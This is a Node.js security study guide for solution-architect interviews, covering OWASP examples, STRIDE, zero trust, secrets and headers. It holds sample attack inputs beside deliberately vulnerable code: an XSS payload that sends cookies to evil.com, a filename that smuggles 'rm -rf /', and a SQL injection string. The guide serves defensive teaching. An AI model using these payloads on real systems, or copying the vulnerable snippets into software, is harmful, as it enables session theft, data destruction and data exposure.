# Security Architecture for Solution Architects

> **Interview one-liner**: "Security isn't a layer — it's a property of every layer. Defence in depth means if one control fails, the next one catches it."

---

## Defence in Depth — The Onion Model

```
Internet
  │
  ▼
┌─────────────────────────┐
│ WAF (block SQL injection, │
│ XSS, bot traffic)        │
├─────────────────────────┤
│ API Gateway (rate limit, │
│ API key validation)      │
├─────────────────────────┤
│ Network (VPC, firewalls, │
│ security groups)         │
├─────────────────────────┤
│ Application (auth, RBAC, │
│ input validation)        │  ← Where YOUR code lives
├─────────────────────────┤
│ Data (encryption at rest,│
│ column-level encryption) │
├─────────────────────────┤
│ Secrets (Vault, KMS,     │
│ never in code)           │
└─────────────────────────┘

Each layer assumes ALL layers above it have been compromised.
```

---

## OWASP Top 10 — Node.js Examples

### 1. Injection (SQL, NoSQL, Command)

```javascript
// ❌ BAD — SQL injection
app.get('/users', async (req, res) => {
  const result = await pool.query(`SELECT * FROM users WHERE name = '${req.query.name}'`);
  // Input: ' OR 1=1 --  → Returns ALL users
});

// ✅ GOOD — Parameterised query (ALWAYS use this)
app.get('/users', async (req, res) => {
  const result = await pool.query('SELECT * FROM users WHERE name = $1', [req.query.name]);
  // Input is treated as data, never as SQL code
});

// ❌ BAD — Command injection
const { exec } = require('child_process');
exec(`convert ${req.body.filename} output.pdf`);
// Input: "file.jpg; rm -rf /" → Deletes everything

// ✅ GOOD — Use execFile (no shell interpretation)
const { execFile } = require('child_process');
execFile('convert', [req.body.filename, 'output.pdf']);
```

### 2. Broken Access Control

```javascript
// ❌ BAD — IDOR (Insecure Direct Object Reference)
app.get('/orders/:id', async (req, res) => {
  const order = await db.getOrder(req.params.id);
  res.json(order); // Anyone can see any order by guessing IDs!
});

// ✅ GOOD — Always check ownership
app.get('/orders/:id', async (req, res) => {
  const order = await db.getOrder(req.params.id);
  if (!order) return res.status(404).json({ error: 'Not found' });
  if (order.userId !== req.user.id && !req.user.roles.includes('admin')) {
    return res.status(403).json({ error: 'Forbidden' });
  }
  res.json(order);
});
```

### 3. Cryptographic Failures

```javascript
// ❌ BAD — Storing passwords in plaintext or MD5
await db.query('INSERT INTO users (password) VALUES ($1)', [password]);
await db.query('INSERT INTO users (password) VALUES ($1)', [md5(password)]);

// ✅ GOOD — bcrypt with cost factor 12
const bcrypt = require('bcrypt');
const hash = await bcrypt.hash(password, 12);
await db.query('INSERT INTO users (password_hash) VALUES ($1)', [hash]);

// Verification
const valid = await bcrypt.compare(inputPassword, storedHash);
```

### 4. Security Misconfiguration

```javascript
// ✅ Helmet — sets 15+ security headers in one line
const helmet = require('helmet');
app.use(helmet());
// Sets: Content-Security-Policy, X-Content-Type-Options, X-Frame-Options,
// Strict-Transport-Security, X-XSS-Protection, etc.

// ✅ CORS — whitelist specific origins
const cors = require('cors');
app.use(cors({
  origin: ['https://myapp.com', 'https://admin.myapp.com'],
  methods: ['GET', 'POST', 'PUT', 'DELETE'],
  credentials: true,
}));

// ❌ NEVER in production:
app.use(cors({ origin: '*' }));  // Allows any website to call your API
```

### 5. XSS (Cross-Site Scripting)

```javascript
// ❌ BAD — rendering user input as HTML
res.send(`<h1>Welcome, ${req.query.name}</h1>`);
// Input: <script>document.location='https://evil.com/steal?c='+document.cookie</script>

// ✅ GOOD — escape/sanitise output
const sanitizeHtml = require('sanitize-html');
const safeName = sanitizeHtml(req.query.name);
res.send(`<h1>Welcome, ${safeName}</h1>`);

// ✅ BETTER — use templating engines that auto-escape (EJS, Handlebars)
// ✅ BEST — use React/Vue/Angular (auto-escape by default)
```

---

## Threat Modelling — STRIDE

> **Mnemonic**: "**S**ome **T**hreats **R**equire **I**mmediate **D**aily **E**ffort"

| Threat | Meaning | Example | Mitigation |
| --- | --- | --- | --- |
| **S**poofing | Impersonating someone | Stolen JWT, forged API key | MFA, token rotation, mTLS |
| **T**ampering | Modifying data in transit | Man-in-the-middle changing prices | TLS, signed payloads, checksums |
| **R**epudiation | Denying an action | "I never made that purchase" | Audit logs, signed events |
| **I**nformation Disclosure | Leaking data | Error stack traces in API, verbose logs | Error sanitisation, log redaction |
| **D**enial of Service | Making system unavailable | Request floods, regex DoS | Rate limiting, WAF, input validation |
| **E**levation of Privilege | Gaining higher access | JWT role manipulation, IDOR | RBAC checks, signed tokens, principle of least privilege |

### How to Use STRIDE in an Interview

> "When designing a system, I walk through **STRIDE** for each component. For example, for a payment API:  
> - **Spoofing**: mTLS between services + JWT with short expiry for users  
> - **Tampering**: Request signing for payment amounts, TLS everywhere  
> - **Repudiation**: Audit log every payment event with user ID, timestamp, IP  
> - **Information Disclosure**: Never log credit card numbers, mask PII in logs  
> - **DoS**: Rate limit per user, circuit breaker to payment gateway  
> - **Elevation**: RBAC middleware, verify ownership on every resource access"

---

## Zero Trust Architecture

```
Traditional (Castle-and-Moat):
  "Everything inside the VPC is trusted"
  → One compromised service = total breach

Zero Trust:
  "Never trust, always verify — even inside the network"
```

### Zero Trust Principles

| Principle | Implementation |
| --- | --- |
| **Verify explicitly** | Authenticate + authorise EVERY request (not just at the edge) |
| **Least privilege** | Service accounts with minimal permissions, short-lived tokens |
| **Assume breach** | Encrypt internal traffic (mTLS), segment networks, audit everything |

```javascript
// Zero Trust in microservices — mTLS between ALL services
// service-a/index.js
const https = require('https');
const fs = require('fs');

const options = {
  key: fs.readFileSync('certs/service-a.key'),
  cert: fs.readFileSync('certs/service-a.crt'),
  ca: fs.readFileSync('certs/ca.crt'),
  requestCert: true,           // Require client certificates
  rejectUnauthorized: true,    // Reject unknown certs
};

https.createServer(options, app).listen(443);

// Or with service mesh (Istio) — mTLS is automatic:
// apiVersion: security.istio.io/v1beta1
// kind: PeerAuthentication
// spec:
//   mtls:
//     mode: STRICT  ← All traffic must be mTLS
```

---

## Secrets Management

```
NEVER:  ❌ Secrets in code
NEVER:  ❌ Secrets in .env files committed to git
NEVER:  ❌ Secrets in Docker images
NEVER:  ❌ Secrets in logs

ALWAYS: ✅ Secrets in environment variables (injected at runtime)
BETTER: ✅ Secrets manager (AWS Secrets Manager, HashiCorp Vault)
BEST:   ✅ Short-lived, auto-rotating secrets from Vault
```

```javascript
// ✅ Environment variables (minimum acceptable)
const dbPassword = process.env.DB_PASSWORD;
if (!dbPassword) throw new Error('DB_PASSWORD is required');

// ✅ BETTER — AWS Secrets Manager
const { SecretsManager } = require('@aws-sdk/client-secrets-manager');
const client = new SecretsManager({ region: 'us-east-1' });

async function getSecret(secretName) {
  const response = await client.getSecretValue({ SecretId: secretName });
  return JSON.parse(response.SecretString);
}

// Cache secret in memory, refresh every 15 minutes
let cachedSecret = null;
let secretExpiry = 0;

async function getDbCredentials() {
  if (Date.now() < secretExpiry && cachedSecret) return cachedSecret;
  cachedSecret = await getSecret('prod/db-credentials');
  secretExpiry = Date.now() + 15 * 60 * 1000;
  return cachedSecret;
}
```

---

## Input Validation — The First Defence

```javascript
const Joi = require('joi');

// Define schema ONCE, reuse everywhere
const createOrderSchema = Joi.object({
  items: Joi.array().items(Joi.object({
    productId: Joi.string().uuid().required(),
    quantity: Joi.number().integer().min(1).max(100).required(),
  })).min(1).max(50).required(),
  shippingAddress: Joi.string().max(500).required(),
  couponCode: Joi.string().alphanum().max(20).optional(),
});

// Validation middleware
function validate(schema) {
  return (req, res, next) => {
    const { error, value } = schema.validate(req.body, {
      abortEarly: false,
      stripUnknown: true,  // Remove fields not in schema
    });
    if (error) {
      return res.status(400).json({
        error: 'Validation failed',
        details: error.details.map(d => d.message),
      });
    }
    req.body = value;  // Use validated & sanitised data
    next();
  };
}

app.post('/orders', validate(createOrderSchema), createOrder);
```

---

## Security Headers Cheatsheet

| Header | Purpose | Value |
| --- | --- | --- |
| `Strict-Transport-Security` | Force HTTPS | `max-age=31536000; includeSubDomains` |
| `Content-Security-Policy` | Prevent XSS, data injection | `default-src 'self'` |
| `X-Content-Type-Options` | Prevent MIME sniffing | `nosniff` |
| `X-Frame-Options` | Prevent clickjacking | `DENY` |
| `X-XSS-Protection` | Browser XSS filter | `0` (let CSP handle it) |
| `Referrer-Policy` | Control referrer info | `strict-origin-when-cross-origin` |

---

## Interview Scenarios

### "How do you secure a Node.js API?"

> "**Defence in depth**, layer by layer: 1) **WAF** at the edge (block common attacks). 2) **API Gateway** with rate limiting and API key validation. 3) **Helmet** for security headers, CORS whitelist. 4) **Input validation** with Joi on every endpoint. 5) **Parameterised queries** (never string interpolation). 6) **bcrypt** for passwords, encryption at rest. 7) **JWT with short expiry** + refresh tokens. 8) **RBAC** on every route. 9) **Audit logs** for sensitive operations. 10) **Secrets** in Vault or env vars, never in code."

### "What's your approach to threat modelling?"

> "I use **STRIDE** — walk through each component and ask: Can someone Spoof identity? Tamper with data? Deny actions? Leak information? Deny service? Escalate privileges? For each threat, I identify the control: mTLS, signing, audit logs, redaction, rate limiting, RBAC. Then I prioritise by risk = likelihood × impact."

### "Explain Zero Trust to a non-technical stakeholder."

> "Traditional security is like a castle — strong walls but once you're inside, you can go anywhere. Zero Trust treats every door inside the castle as locked too. Every person and service must prove who they are at every door, even internal ones. This means if an attacker gets past one door, they're stuck — they can't move freely."

---

## Key Takeaways

1. **Defence in Depth** — WAF → Gateway → Network → App → Data → Secrets
2. **OWASP Top 5 Node.js fixes**: Parameterised queries, ownership checks, bcrypt, helmet, auto-escaping templates
3. **STRIDE** for threat modelling — covers 6 threat categories
4. **Zero Trust** = never trust, always verify, even internally (mTLS between services)
5. **Secrets**: NEVER in code. Environment vars at minimum, Vault ideally
6. **Validate ALL input** at system boundaries with Joi schemas
7. **Security headers** via Helmet (one line of code, 15+ headers)
